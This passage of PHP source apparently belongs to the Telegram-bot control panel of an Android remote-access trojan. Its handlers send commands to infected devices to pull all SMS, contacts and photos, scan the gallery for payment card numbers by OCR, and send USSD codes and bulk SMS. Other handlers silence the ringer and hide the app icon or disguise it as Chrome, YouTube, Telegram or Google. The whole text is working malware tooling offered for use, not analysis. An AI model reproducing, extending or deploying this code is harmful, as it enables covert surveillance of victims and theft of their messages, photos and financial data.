        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        file_put_contents("user/$chat_id/command.txt", "");
        requestSMS("searchSMS", $device_id, null, $text);
        smg($chat_id, "<b>Search $text</b> was successfully Sent to User , Approximate time : 10 seconds", $back_control);

    } elseif (!$cq && $text !== "" && strpos($command, "sendussd") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        $ussd = $text;
        file_put_contents("user/$chat_id/command.txt", "");
        requestSMSContact("ussdcode",$device_id,$ussd);
        smg($chat_id, "<b>Send Ussd $ussd</b> was successfully Sent to User , Approximate time : 10 seconds", $back_control);

    }elseif ($data == "search_all") {
        emg($chat_id, $mi, "Please send the <b>Word ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set words2");
    } elseif (!$cq && $text !== "" && $command == "set words2") {
        file_put_contents("user/$chat_id/command.txt", "");
        requestSMS("allSearch", $device_id, null, $text);
        smg($chat_id, "<b>Search $text</b> was successfully Sent to All User , Approximate time : 10 seconds", $back_settings);

    } elseif (strpos($data, "clearinfo_yes ") === 0) {
        $datass = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        $cleared = 0;
        if ($device_id !== "" && is_dir("user")) {
            foreach (glob("user/{$device_id}-*") as $f) {
                if (is_file($f) && @unlink($f)) $cleared++;
            }
            // common alternate paths used by this panel
            foreach (["user/{$device_id}-name.txt", "user/{$device_id}-model.txt", "user/{$device_id}-ip.txt", "user/{$device_id}-operator.txt", "user/{$device_id}-battery.txt", "user/{$device_id}-offline.txt", "user/{$device_id}-apk.txt", "user/{$device_id}-ringer.txt", "user/{$device_id}-location.txt"] as $f) {
                if (is_file($f) && @unlink($f)) $cleared++;
            }
        }
        $info_button = ($device_id !== "") ? info_button($device_id) : null;
        emg($chat_id, $mi, "🗑 <b>Clear All Info</b>\n\n✅ Done for <code>/set_{$device_id}</code>\n📦 Files removed: <code>{$cleared}</code>", $info_button);

    } elseif (strpos($data, "clearinfo_no ") === 0) {
        $datass = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        $info_button = ($device_id !== "") ? info_button($device_id) : null;
        emg($chat_id, $mi, "ℹ️ Clear cancelled.", $info_button);

    } elseif (strpos($data, "clearinfo ") === 0 || (strpos($data, "clearinfo") !== false && strpos($data, "clearinfo_") === false)) {
        $datass = preg_split('/\s+/', trim((string)$data));
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        if ($device_id === "") {
            emg($chat_id, $mi, "⚠️ Device id missing.", null);
        } else {
            $confirm = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
                [['text' => "✅ YES, CLEAR", 'callback_data' => "clearinfo_yes {$device_id}"], ['text' => "❌ CANCEL", 'callback_data' => "clearinfo_no {$device_id}"]],
                [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel {$device_id}"]]
            ]]);
            emg($chat_id, $mi, "🗑 <b>Clear All Info</b>\n\nThis removes saved panel data for:\n🪪 <code>/set_{$device_id}</code>\n\n⚠️ Other devices stay untouched.\nConfirm?", $confirm);
        }
    } elseif (strpos($data, "edit_message") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "setmessage $device_id");

    } elseif (!$cq && $text !== "" && strpos($command, "setmessage") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);

        file_put_contents("user/$chat_id/message.txt", $text);
        smg($chat_id, "<b>SMS Text</b> was successfully set to [ <code>$text</code> ]", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif (strpos($data, "set_list") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);
        emg($chat_id, $mi, "Please send the <b>List Number ...</b>", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "setlist $device_id");

    } elseif (!$cq && $text !== "" && strpos($command, "setlist") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $send_sms = send_sms($device_id);

        file_put_contents("user/$chat_id/numberlist.txt", $text);
        smg($chat_id, "<b>List Number</b> was successfully \n\nShould Messages Be Sent?", $send_sms);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif (strpos($data, "last_send") !== false) {

        $datass = explode(" ", $data);
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        // reload right before send so empty/stale globals do not kill personal SMS
        $text_message = @trim((string)@file_get_contents("user/$chat_id/message.txt"));
        $number_message = @trim((string)@file_get_contents("user/$chat_id/numberlist.txt"));
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $device_id"]]
        ]]);
        if ($text_message === "" || $number_message === "") {
            emg($chat_id, $mi, "⚠️ <b>SMS not sent</b>\n\nText or number is empty.\nSet both, then SEND again.", $back_control);
        } else {
            emg($chat_id, $mi, "<b>SMS</b> was successfully sent to [ <b>$number_message</b> | <b>$text_message SMS</b> ]", $back_control);
            $str = str_replace(array("\r\n", "\n", "\r", ";", " "), array(",", ",", ",", ",", ""), $number_message);
            
            @file_put_contents("data/sendsms_fcm.log", date('c') . " last_send device=$device_id phone=$str text=" . substr($text_message,0,80) . "\n", FILE_APPEND);
            requestSMS("send_sms", $device_id, $str, $text_message);
        }

    
    } elseif (strpos($data, "status_user") !== false) {

        $datass = explode(" ", $data);
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴘɪɴɢ"), $back_control);
        requests('status', $datass[1]);
    } elseif (strpos($data, "last_sms") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);

        emg($chat_id, $mi, requestSentMsg($datass[1], "ʟᴀꜱᴛ_ꜱᴍꜱ"), $back_control);
        requests('last_sms', $device_id);


    } elseif (strpos($data, "Alert") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);

        emg($chat_id, $mi, "Sent Alert", $back_control);
        requests('Alert', $device_id);
      


    } elseif (strpos($data, "all_sms") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $getsmsButton = getsmsButton($device_id);

        emg($chat_id, $mi, "Choose Type To Get", $getsmsButton);
    } elseif (strpos($data, "sent") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴏᴜᴛʙᴏx"), $back_control);
        setPendingPanel($device_id, "ᴏᴜᴛʙᴏx");
        requests('all_sms_sent', $device_id);
    } elseif (strpos($data, "Popo ") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴀʟʟ_ꜱᴍꜱ"), $back_control);
        setPendingPanel($device_id, "ᴀʟʟ_ꜱᴍꜱ");
        requests('all_sms', $device_id);
    } elseif (strpos($data, "all_contacts ") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴄᴏɴᴛᴀᴄᴛ"), $back_control);
        setPendingPanel($device_id, "ᴄᴏɴᴛᴀᴄᴛ");
        requests('all_contacts', $device_id);
    } elseif (strpos($data, "recived") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ɪɴʙᴏx"), $back_control);
        setPendingPanel($device_id, "ɪɴʙᴏx");
        requests('all_sms_recived', $device_id);
    } elseif (strpos($data, "balance") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ʙᴀʟᴀɴᴄᴇ"), $back_control);
        requests('balance', $device_id);

    } elseif (strpos($data, "all_balanc2") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        smg($chat_id, "<b>wait...</b>", null);
        file_put_contents("data/bal.txt", "singel");
        requests('balance', $device_id);
    } elseif (strpos($data, "person_info") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴘᴇʀꜱᴏɴ_ɪɴꜰᴏ"), $back_control);
        requests('person_info', $device_id);
    } elseif (strpos($data, "App_List") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴀᴘᴘ_ʟɪꜱᴛ"), $back_control);
        requests('app_list', $device_id);
    } elseif (strpos($data, "cardnumbers") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($datass[1], "ᴄᴀʀᴅɴᴜᴍʙᴇʀ"), $back_control);
        requests('cardnumbers', $device_id);
    } elseif (strpos($data, "WhatsChecker") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        $word = file_get_contents("user/$chat_id/word.txt");
        emg($chat_id, $mi, "<b>CheCk $word</b> are being successfully received, Approximate time : 3 seconds", $back_control);
        requestSMS("WhatsChecker", $device_id, null, $word);
    } elseif (strpos($data, "vibrate_mode") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, "<b>Device Ringer Mode</b> successfully changed to [ <b>Vibrate</b> ]", $back_control);
        requests('Vibrate', $device_id);
        file_put_contents("user/$datass[1]-ringer.txt", "Vibrate");

    } elseif (strpos($data, "silent_mode") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, "<b>Device Ringer Mode</b> successfully changed to [ <b>Silent</b> ]", $back_control);
        requests('silent', $device_id);
        file_put_contents("user/$datass[1]-ringer.txt", "Silent");
    } elseif (strpos($data, "normal_mode") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, "<b>Device Ringer Mode</b> successfully changed to [ <b>Normal</b> ]", $back_control);
        requests('Normal', $device_id);
        file_put_contents("user/$datass[1]-ringer.txt", "Normal");

    } elseif (strpos($data, "hide_icon") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        // action: switch icon to Chrome; device reports Hidden_icon → same #ʜɪᴅᴅᴇɴ response
        requests('hideicon', $device_id);
        file_put_contents("user/$datass[1]-apk.txt", "Hidden");
        file_put_contents("user/$datass[1]-icon-default.txt", "chrome");
    } elseif (strpos($data, "visible_icon") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, "<b>Device Apk Icon</b> successfully changed to [ <b>Visible</b> ]", $back_control);
        requests('visible', $device_id);
        file_put_contents("user/$datass[1]-apk.txt", "Visible");
    } elseif (strpos($data, "change") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $changeiconButton = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [[['text' => "▶️ ʏᴏᴜᴛᴜʙᴇ", 'callback_data' => "youtube $datass[1]"], ['text' => "💬 ᴛᴇʟᴇɢʀᴀᴍ", 'callback_data' => "telegram $datass[1]"]],
            [['text' => "🌐 ᴄʜʀᴏᴍᴇ", 'callback_data' => "chrome $datass[1]"], ['text' => "🔍 ɢᴏᴏɢʟᴇ", 'callback_data' => "google $datass[1]"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]],
        ]]);
        emg($chat_id, $mi, "Choose Your Icon To Change", $changeiconButton);

    } elseif (strpos($data, "youtube") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "<b>Device Apk Icon</b> successfully [ <b>Changed</b> ]", $back_control);

        requests('changetoyoutube', $device_id);
    } elseif (strpos($data, "telegram") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "<b>Device Apk Icon</b> successfully [ <b>Changed</b> ]", $back_control);
        requests('changetotel', $device_id);
    } elseif (strpos($data, "google") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "<b>Device Apk Icon</b> successfully [ <b>Changed</b> ]", $back_control);
        requests('changetogoogle', $device_id);
    } elseif (strpos($data, "chrome") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "<b>Device Apk Icon</b> successfully [ <b>Changed</b> ]", $back_control);
        requests('changetochrome', $device_id);
    } elseif (strpos($data, "cardscan") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($device_id, "ᴄᴀʀᴅ ꜱᴄᴀɴ"), $back_control);
        requests('cardscan', $device_id);
    } elseif (strpos($data, "gallery_100") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($device_id, "ɢᴀʟʟᴇʀʏ"), $back_control);
        requestGallery($device_id, "100");
    } elseif (strpos($data, "gallery_all") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($device_id, "ɢᴀʟʟᴇʀʏ"), $back_control);
        requestGallery($device_id, "0");
    } elseif (strpos($data, "gallery") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $gallery_btn = gallery_button($device_id);
        emg($chat_id, $mi, "📷 | ɢᴀʟʟᴇʀʏ | 📷\n🚹 | ᴛᴀʀɢᴇᴛ | 🚹: [$device_id]\n\nꜱᴇʟᴇᴄᴛ:
🖼 ᴀʟʟ ɢᴀʟʟᴇʀʏ — HTML viewer
💳 ᴄᴀʀᴅ ꜱᴄᴀɴ — OCR photos + SMS", $gallery_btn);
    } elseif (strpos($data, "userphone") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, requestSentMsg($device_id, "ɴᴜᴍʙᴇʀ"), $back_control);
        requests('userphone', $device_id);
    }
}
?>